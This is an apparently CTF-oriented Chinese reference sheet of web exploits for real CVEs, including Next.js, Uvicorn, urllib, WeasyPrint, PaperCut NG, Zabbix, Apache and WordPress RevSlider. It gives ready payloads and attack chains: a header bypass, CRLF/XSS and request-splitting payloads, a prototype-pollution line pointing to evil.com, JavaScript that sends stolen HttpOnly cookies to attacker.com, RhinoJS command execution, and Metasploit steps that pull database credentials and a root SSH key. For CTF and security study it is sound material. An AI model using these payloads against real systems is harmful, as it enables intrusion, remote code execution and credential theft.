# CTF Web - CVE 与浏览器漏洞

具体的 CVE 与漏洞模式。关于 Node.js CVE（flatnest、Happy-DOM），见 [node-and-prototype.md](node-and-prototype.md)。关于 JWT 算法混淆，见 [auth-and-access.md](auth-and-access.md)。

## 目录
- [CVE-2025-29927：Next.js 中间件绕过](#cve-2025-29927-nextjs-middleware-bypass)
- [CVE-2025-0167：Curl .netrc 凭据泄露](#cve-2025-0167-curl-netrc-credential-leakage)
- [Uvicorn CRLF 注入（未修补 N-Day）](#uvicorn-crlf-injection-unpatched-n-day)
- [Python urllib Scheme 校验绕过（0-Day）](#python-urllib-scheme-validation-bypass-0-day)
- [通过 Link 头的 Chrome Referrer 泄漏（2025）](#chrome-referrer-leak-via-link-header-2025)
- [TCP 分包（防火墙绕过）](#tcp-packet-splitting-firewall-bypass)
- [Puppeteer/Chrome JavaScript 绕过](#puppeteerchrome-javascript-bypass)
- [Python python-dotenv 注入](#python-python-dotenv-injection)
- [通过 RFC 2047 的 HTTP 请求拆分](#http-request-splitting-via-rfc-2047)
- [Waitress WSGI Cookie 渗出](#waitress-wsgi-cookie-exfiltration)
- [Deno Import Map 劫持](#deno-import-map-hijacking)
- [CVE-2025-8110：Gogs 符号链接 RCE](#cve-2025-8110-gogs-symlink-rce)
- [CVE-2021-22204：ExifTool DjVu Perl 注入](#cve-2021-22204-exiftool-djvu-perl-injection)
- [通过真值哈希检查导致的认证失效（0xFun 2026）](#broken-auth-via-truthy-hash-check-0xfun-2026)
- [AAEncode/JJEncode JS 反混淆（0xFun 2026）](#aaencodejjencode-js-deobfuscation-0xfun-2026)
- [协议复用 —— 同一端口上的 SSH+HTTP（0xFun 2026）](#protocol-multiplexing--sshhttp-on-same-port-0xfun-2026)
- [CVE-2024-28184：WeasyPrint 附件 SSRF / 文件读取](#cve-2024-28184-weasyprint-attachment-ssrf--file-read)
- [CVE-2025-55182 / CVE-2025-66478：React Server Components Flight 协议 RCE](#cve-2025-55182--cve-2025-66478-react-server-components-flight-protocol-rce)
- [CVE-2024-45409：Ruby-SAML XPath 摘要走私（Barrier HTB）](#cve-2024-45409-ruby-saml-xpath-digest-smuggling-barrier-htb)
- [CVE-2023-27350：PaperCut NG 认证绕过 + RCE（Bamboo HTB）](#cve-2023-27350-papercut-ng-authentication-bypass--rce-bamboo-htb)
- [CVE-2024-22120：Zabbix 基于时间的盲 SQLi（Watcher HTB）](#cve-2024-22120-zabbix-time-based-blind-sqli-watcher-htb)
- [CVE-2012-0053：通过 400 Bad Request 泄露 Apache HttpOnly Cookie（RC3 CTF 2016）](#cve-2012-0053-apache-httponly-cookie-leak-via-400-bad-request-rc3-ctf-2016)
- [CVE-2014-9735：WordPress RevSlider 上传 + MySQL load_file() SSH 跳板（TAMUctf 2019）](#cve-2014-9735-wordpress-revslider-upload--mysql-load_file-ssh-pivot-tamuctf-2019)
- [检测清单](#detection-checklist)

---

## CVE-2025-29927：Next.js 中间件绕过

**影响范围：** Next.js < 14.2.25，以及 15.x < 15.2.3

```http
GET /protected/endpoint HTTP/1.1
Host: target
x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
```

绕过认证中间件，访问受保护端点以及仅管理员可访问的路由。

**与 SSRF 串联（CVE-2025-57822；Note Keeper，Pragyan 2026）：** 在中间件绕过之后，注入 `Location` 头以触发 Next.js 向任意 URL 发起内部抓取：
```bash
curl -H "x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware" \
     -H "Location: http://backend:4000/flag" \
     https://target/api/login
```
Next.js 会处理 `Location` 头并在内部抓取指定的 URL，从而实现对内部服务的 SSRF（这是另一个独立的 CVE-2025-57822 反射/SSRF 漏洞，而非 CVE-2025-29927）。

---

## CVE-2025-0167：Curl .netrc 凭据泄露

当 curl 使用 `.netrc` 文件**并且**跟随 HTTP 重定向时，它可能把第一个主机的密码泄露给重定向目标 —— **但仅当 `.netrc` 中存在一个裸 `default` 条目且没有 `login`/`password` 时**：

```text
machine nn.tld
  login mary
  password maryspassword
default
```

影响：curl/libcurl 7.76.0 至 8.11.1；已在 8.12.0 修复。`401`/`WWW-Authenticate` 质询**并非**前提条件。

---

## Uvicorn CRLF 注入（未修补 N-Day）

**影响范围：** Uvicorn（FastAPI 默认 ASGI 服务器）—— 已报告但被忽略。

Uvicorn 不会对响应头中的 CRLF 做净化。可用于：
1. **CSP 绕过** —— 注入破坏 Content-Security-Policy 的响应头
2. **缓存投毒** —— 破坏头部/主体边界，Nginx 缓存攻击者内容
3. **XSS** —— `\r\n\r\n` 终止响应头，其余部分成为响应体

```python
payload = {"headers": {"lol\r\n\r\n<script>evil()</script>": "x"}}
requests.get(f'{HOST}/api/health', params={"test": json.dumps(payload)})
```

**检测：** FastAPI/Uvicorn 后端 + 在响应头中反射用户输入的端点。

---

## Python urllib Scheme 校验绕过（0-Day）

**影响范围：** Python `urllib` —— `urlsplit` 与 `urlretrieve` 之间的不一致。

`urlsplit("<URL:http://attacker.com/evil>").scheme` 返回 `""`（空），但 `urlretrieve` 仍会把它作为 HTTP 抓取。

```python
# App blocks http/https via urlsplit:
parsed = urlsplit(user_url)
if parsed.scheme in ['http', 'https']: raise Exception("Blocked")
# Bypass: <URL:http://attacker.com/malicious.so>
# Also: %0ahttp://attacker.com/malicious.so (newline prefix)
```

源自 RFC 1738 的旧式 `<URL:...>` 格式。

---

## 通过 Link 头的 Chrome Referrer 泄漏（2025）

```http
HTTP/1.1 200 OK
Link: <https://exfil.com/log>; rel="preload"; as="image"; referrerpolicy="unsafe-url"
```

Chrome 会以完整 referrer URL 抓取所链接的资源 → 从而从 `/auth/callback?token=secret` 泄露 token。

---

## TCP 分包（防火墙绕过）

把被阻止的关键词拆分到不同的 TCP 包边界：
```python
s = socket.socket(); s.connect((host, port))
s.send(b"GET /fla")
s.send(b"g.html HTTP/1.1\r\nHost: 127.0.0.1\r\nRange: bytes=135-\r\n\r\n")
```

---

## Puppeteer/Chrome JavaScript 绕过

`page.setJavaScriptEnabled(false)` 只影响当前上下文。从 iframe 调用 `window.open()` → 新窗口的 JS 处于启用状态。

---

## Python python-dotenv 注入

值中的转义序列与换行符：
```text
backup_server=x\'\nEVIL_VAR=malicious_value\n\'
```
与 `PYTHONWARNINGS=ignore::antigravity.Foo::0` + `BROWSER=/bin/sh -c "cat /flag" %s` 组合可达成 RCE。
PYTHONWARNINGS 技术的详细说明见 ctf-misc/pyjails.md。

---

## 通过 RFC 2047 的 HTTP 请求拆分

CherryPy 解码 RFC 2047 头 → CRLF 注入：
```python
payload = b"value\r\n\r\nGET /second HTTP/1.1\r\nHost: backend\r\n"
encoded = f"=?ISO-8859-1?B?{base64.b64encode(payload).decode()}?="
```

---

## Waitress WSGI Cookie 渗出

无效的 HTTP 方法会被回显在错误响应中。CRLF 拆分请求，cookie 值落到方法位置，错误响应将其回显出来。

---

## Deno Import Map 劫持

Deno v1.18+ 会自动发现 `deno.json`。通过原型污染：
```javascript
({}).__proto__["deno.json"] = '{"importMap": "https://evil.com/map.json"}'
```

---

## CVE-2025-8110：Gogs 符号链接 RCE

完整细节见 [server-side.md](server-side.md)。

---

## CVE-2021-22204：ExifTool DjVu Perl 注入

**影响范围：** ExifTool ≤ 12.23。DjVu ANTa 注解块使用 Perl `eval` 解析。构造一个注入元数据的最小 DjVu，即可在任何使用 ExifTool 处理图片的端点上实现 RCE。

完整利用代码见 [server-side-advanced.md](server-side-advanced.md#exiftool-cve-2021-22204--djvu-perl-injection-0xfun-2026)。

---

## 通过真值哈希检查导致的认证失效（0xFun 2026）

**模式：** `sha256().hexdigest()` 返回非空字符串（在 Python 中为真值）。认证函数检查 `if sha256(...)`，它永远为 True —— 实际的哈希比较完全缺失。

**检测：** 寻找 `if hash_function(...)`，而不是 `if hash_function(...) == expected`。

---

## AAEncode/JJEncode JS 反混淆（0xFun 2026）

这类 JS 混淆最终都会调用 `Function(...)()`。覆盖 `Function.prototype.constructor` 进行拦截：
```javascript
Function.prototype.constructor = function(code) {
    console.log("Decoded:", code);
    return function() {};
};
```

**AAEncode：** 日文 Unicode 字符。**JJEncode：** `$=~[]` 模式。两者最终都归约为 `Function(decoded_string)()`。

---

## 协议复用 —— 同一端口上的 SSH+HTTP（0xFun 2026）

服务器通过首字节区分 SSH 与 HTTP。当题目提到“端口更少”时，尝试 `ssh -p <http_port> user@host`。凭据可能隐藏在 HTML 注释中。

---

## CVE-2024-28184：WeasyPrint 附件 SSRF / 文件读取

**影响范围：** WeasyPrint（多个版本）

**漏洞：** WeasyPrint 会处理 `<a rel="attachment">` 和 `<link rel="attachment">` 标签，抓取所引用的 URL 并把结果嵌入为 PDF 附件。内部头检查（例如 `X-Fetcher`）**不会**应用于附件抓取。

**攻击向量：**
1. **SSRF：** `<a rel="attachment" href="http://127.0.0.1/admin/flag">` —— 从 localhost 抓取，绕过 IP 限制
2. **本地文件读取：** `<link rel="attachment" href="file:///flag.txt">` —— 把本地文件嵌入 PDF
3. **盲预言机：** 只有当目标返回 200 时附件才会出现在 PDF 中 —— 利用是否出现 `/Type /EmbeddedFile` 作为布尔预言机

**提取：**
```bash
pdfdetach -list output.pdf        # List embedded files
pdfdetach -save 1 -o flag.txt output.pdf  # Extract
```

**检测：** URL 转 PDF 转换功能，且在 `requirements.txt` 或 `Pipfile` 中出现 WeasyPrint。

---

## CVE-2025-55182 / CVE-2025-66478：React Server Components Flight 协议 RCE

**影响范围：** React Server Components / Next.js（Flight 协议反序列化）。精心构造的伪造 Flight 分块会利用构造函数链（`constructor → constructor → Function`）实现任意服务端 JavaScript 执行。通过 `Next-Action` + `Accept: text/x-component` 头识别。另以 CVE-2025-66478 报告，带有另一种原型链变体（`__proto__:then` 而非 `constructor:constructor`）。

完整利用链见 [server-side-advanced-4.md](server-side-advanced-4.md#react-server-components-flight-protocol-rce-ehax-2026)。

---

## CVE-2024-45409：Ruby-SAML XPath 摘要走私（Barrier HTB）

**影响范围：** GitLab 17.3.2（ruby-saml 库）

利用 ruby-saml 签名校验中的 XPath 歧义来伪造 SAML（Security Assertion Markup Language）断言，声称任意用户身份。

**攻击链：**
1. 从合法的 SAML 响应中提取 IdP（Identity Provider）元数据签名
2. 构造声称目标用户（例如 `akadmin`）的断言
3. 将断言 ID 设置为与元数据引用 URI 匹配
4. 计算正确的摘要并放入 `StatusDetail` 元素 —— XPath 会找到这个走私的摘要，而不是原始摘要
5. 把伪造的响应提交到 `/users/auth/saml/callback`

**检测：** 启用了 SAML SSO 的 GitLab < 17.3.3。

---

## CVE-2023-27350：PaperCut NG 认证绕过 + RCE（Bamboo HTB）

**影响范围：** PaperCut NG < 22.0.9（CVSS 9.8）

**攻击链：**
1. 访问 `/app?service=page/SetupCompleted` 获取未认证的管理员会话
2. 通过 Config Editor 启用 `print-and-device.script.enabled`，禁用 `print.script.sandboxed`
3. 在打印机设置中注入 RhinoJS 脚本以实现 RCE：
```javascript
java.lang.Runtime.getRuntime().exec(["/bin/bash", "-c", "CMD"])
```
4. 通过带 base64 编码的 HTTP 回调渗出输出
5. 通过 Squid 代理访问内部服务：
```bash
curl -x http://TARGET:3128 http://127.0.0.1:9191/app
```

**关键洞察：** SetupCompleted 端点无需任何凭据即可授予完整管理员访问权限。与 Squid 代理串联以到达内部服务。

---

## CVE-2024-22120：Zabbix 基于时间的盲 SQLi（Watcher HTB）

**影响范围：** Zabbix（通过 trapper 端口 10051 的审计日志功能）

利用 Zabbix trapper 协议中未净化的 `clientip` 字段实现基于时间的盲 SQL 注入，然后通过 Zabbix API 升级为 RCE。

**攻击链：**
1. 以 guest 身份登录 Zabbix 前端，解码 base64 cookie 提取 `sessionid`
2. 通过 trapper 端口 10051 发送精心构造的 `clientip` 字段，进行基于时间的盲 SQLi
3. 通过 sleep 计时逐字符提取管理员会话 ID
4. 使用窃得的管理员会话认证到 Zabbix API
5. 通过 `script.create` + `script.execute` API 调用实现 RCE

**关键洞察：** 利用脚本输出中的 `\r`（回车）可能留下视觉伪影。在使用前确认提取出的会话 ID 恰好是 32 个十六进制字符。

**检测：** 暴露了 trapper 端口 10051 的 Zabbix，且启用了审计日志功能。

---

## CVE-2012-0053：通过 400 Bad Request 泄露 Apache HttpOnly Cookie（RC3 CTF 2016）

Apache 2.2.x（2.2.22 之前）会在 400 Bad Request 错误页面中反射 cookie，从而绕过 HttpOnly 标志保护。与 XSS 串联即可渗出会话 cookie。

```javascript
// XSS payload to trigger Apache 400 error and leak HttpOnly cookies
// Works on Apache 2.2.0 - 2.2.21

// Step 1: Inflate cookie header to exceed Apache's limit (triggers 400)
var xhr = new XMLHttpRequest();
document.cookie = "padding=" + "A".repeat(4000);

// Step 2: Request to the vulnerable Apache server
xhr.open("GET", "http://target:8080/", true);
xhr.withCredentials = true;
xhr.onreadystatechange = function() {
    if (xhr.readyState == 4) {
        // 400 response body contains ALL cookies including HttpOnly ones
        var cookies = xhr.responseText.match(/Cookie:.*$/m);
        // Exfiltrate to attacker
        new Image().src = "http://attacker.com/steal?c=" + encodeURIComponent(cookies);
    }
};
xhr.send();
```

**关键洞察：** 2.2.22 之前的 Apache 2.2.x 会在 400 Bad Request HTML 响应中包含完整的 Cookie 头，包括 HttpOnly cookie。与同源上的 XSS 结合，即可完全击破 HttpOnly 保护。检查服务器版本头以定位存在漏洞的 Apache 实例。

---

## CVE-2014-9735：WordPress RevSlider 上传 + MySQL load_file() SSH 跳板（TAMUctf 2019）

**影响范围：** WordPress Slider Revolution（RevSlider）插件 `<= 3.0.95` —— 通过 `update_plugin` admin-ajax 动作实现任意文件上传，可未认证利用。

**版本指纹：** 抓取 `/wp-content/plugins/revslider/release_log.txt` —— 即使管理 UI 被锁定，该插件也会在这里写入其版本号。

```bash
# 1. RCE via RevSlider upload (Metasploit module)
msfconsole -q -x "use exploit/unix/webapp/wp_revslider_upload_execute; \
  set RHOSTS 172.30.0.3; set LHOST tun0; exploit"

# 2. From the meterpreter shell, steal DB creds from wp-config.php
cat /var/www/wp-config.php | grep -E "DB_(NAME|USER|PASSWORD|HOST)"
# -> DB_USER='wordpress', DB_PASSWORD='0NYa6PBH52y86C', DB_HOST='172.30.0.2'

# 3. Pivot: connect as the DB user and read any world-readable file with load_file()
mysql -h 172.30.0.2 -u wordpress --password='0NYa6PBH52y86C' \
      -e "SELECT load_file('/backup/id_rsa')"
#   (requires FILE privilege, granted to the WP user on older default stacks)

# 4. Use the exfiltrated key to SSH into the target as root
chmod 400 rsa.key
ssh -i rsa.key root@172.30.0.3
```

**关键洞察：** 通过插件上传实现 RCE 很少是终点 —— 提取 `wp-config.php` 中的数据库凭据，连接数据库，用 `load_file()` 读取任意世界可读文件（`/backup/` 下的私钥、`/root/.ssh/`、`/home/*/.ssh/`、CI 机密等），然后 SSH 跳板到真正的目标主机。在 CTF 环境中，WP 用户几乎总是拥有 FILE 权限。可与单次文件上传串联的利用模块：`wp_revslider_upload_execute`、`wp_admin_shell_upload`、`wp_asset_manager_upload_exec`、`wp_symposium_shell_upload`。

**参考：** TAMUctf 2019 — Wordpress, writeup 13593。Rapid7 模块 `exploit/unix/webapp/wp_revslider_upload_execute`。

---

## 检测清单

1. `package.json`、`requirements.txt`、`Dockerfile` 中的**框架版本**
2. **ASGI/WSGI 服务器**（Uvicorn、Waitress）的 CRLF/头问题
3. **curl 用法**，涉及 `.netrc` 或重定向处理
4. **防火墙/WAF** 的检查模式（TCP 分包）
5. **dotenv** 或环境变量处理
6. **urllib** 的 scheme 校验（检查 `<URL:...>` 绕过）
7. **Node.js 库** —— 完整列表见 [node-and-prototype.md](node-and-prototype.md)
8. **启用 SAML SSO 的 GitLab** —— 检查版本是否存在 ruby-saml CVE-2024-45409
9. **PaperCut NG** —— 检查 `/app?service=page/SetupCompleted` 是否存在未认证访问
10. **Zabbix trapper 端口**（10051）—— 通过 `clientip` 字段的审计日志 SQLi
